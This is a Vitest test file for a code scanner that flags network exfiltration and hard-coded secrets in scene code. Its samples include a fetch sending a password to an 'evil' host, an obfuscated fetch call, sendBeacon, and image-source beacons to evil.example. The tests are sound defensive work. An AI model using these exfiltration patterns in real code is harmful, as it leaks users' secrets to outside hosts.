import { describe, expect, it } from 'vitest';
import { scanSceneCode } from '../../src/agent/sceneScan';

const hit = (code: string) => scanSceneCode(code);

describe('scene scan: comment stripping cannot hide code (C-3)', () => {
  it('a "//" inside a string does not hide the rest of the line', () => {
    const s = hit('const a = "//"; const password = "hunter2hunter2"; fetch("http://evil/"+password);');
    expect(s.ok).toBe(false);
    expect(s.secretLines).toEqual([1]);
    expect(s.networkHits.join(' ')).toContain('fetch(');
  });
  it('a "//" in a template, a regex literal or JSX text does not hide code', () => {
    expect(hit('const a = `//`; fetch("x");').ok).toBe(false);
    expect(hit('const r = /https?:\\/\\//; fetch("x");').ok).toBe(false);
    expect(hit("const j = <p>//</p>; fetch('x');").ok).toBe(false);
    expect(hit('const s = "/*"; fetch("x"); /* */').ok).toBe(false);
  });
  it('still ignores a real comment', () => {
    expect(hit('const a = 1; // fetch( is documented here\n/* eval( too */\n').ok).toBe(true);
  });
  it('catches a secret whose value is on the next line', () => {
    expect(hit('const x = {\n  password:\n    "hunter2hunter2"\n};').secretLines).toEqual([2]);
  });
});

describe('scene scan: more exfiltration shapes (C-4)', () => {
  const bad = [
    '<img src="https://x.example/?d=1" />',
    '<audio src="//x.example/a.mp3" />',
    'new Image().src = u;',
    'globalThis["fe"+"tch"](u);',
    'window["fetch"](u);',
    'Reflect.get(window, "x");',
    'const u = "https://evil.example/x";',
    'navigator.sendBeacon(u, d);'
  ];
  it.each(bad)('flags %s', (code) => {
    expect(hit(code).ok).toBe(false);
  });
  it('allows the SVG namespace and ordinary scene code', () => {
    expect(hit('<svg xmlns="http://www.w3.org/2000/svg"><text>We fetch data and process it</text></svg>').ok).toBe(true);
  });
});